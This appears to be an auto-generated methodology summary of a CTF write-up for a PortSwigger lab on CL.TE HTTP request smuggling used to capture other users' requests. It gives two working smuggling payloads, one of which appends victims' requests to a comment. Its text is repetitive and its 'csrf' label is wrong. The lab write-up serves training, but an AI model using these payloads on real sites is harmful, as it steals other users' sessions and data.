# Exploiting HTTP request smuggling to capture other users' requests

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3FBFC8A2B25413E7`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-9/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-9/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting HTTP request smuggling to capture other users' requests! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting HTTP request smuggling to capture other users' requests! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting HTTP request smuggling to capture other users' requests and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: In here, we can test for HTTP request smuggling. But, we need to determind which type of header does the front-end and back-end server uses. CL.TE: First, we can test CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header). To do so, we need to sent an attack request, then a normal request. Attack request: This request will smuggle a 404 page GET request. Normal request: As you can see, our normal request has been overrided by our attack smuggled request.

Documented artifact:
POST / HTTP/1.1
Host: 0a0b009503762decc15371be0099007c.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
Transfer-Encoding: chunked

0

GET /404pls HTTP/1.1
X-Foo: x

### exploitation: Exploitation (command 2)

Home page: In here, we can test for HTTP request smuggling. But, we need to determind which type of header does the front-end and back-end server uses. CL.TE: First, we can test CL.TE (Front-end uses Content-Length header, back-end uses Transfer-Encoding header). To do so, we need to sent an attack request, then a normal request. Attack request: This request will smuggle a 404 page GET request. Normal request: As you can see, our normal request has been overrided by our attack smuggled request.

Documented artifact:
POST / HTTP/1.1
Host: 0a0b009503762decc15371be0099007c.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 260
Transfer-Encoding: chunked

0

POST /post/comment HTTP/1.1
Cookie: session=ix1mM13Nfy3blSXvkpeuSx2VQC8eANjo
Content-Type: application/x-www-form-urlencoded
Content-Length: 793

csrf=dzIBnytJENliX4HnUuoeIn1UbW3Yh2PJ&postId=1&name=smuggled&email=user%40smuggled.com&website=&comment=

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-9/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-9/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
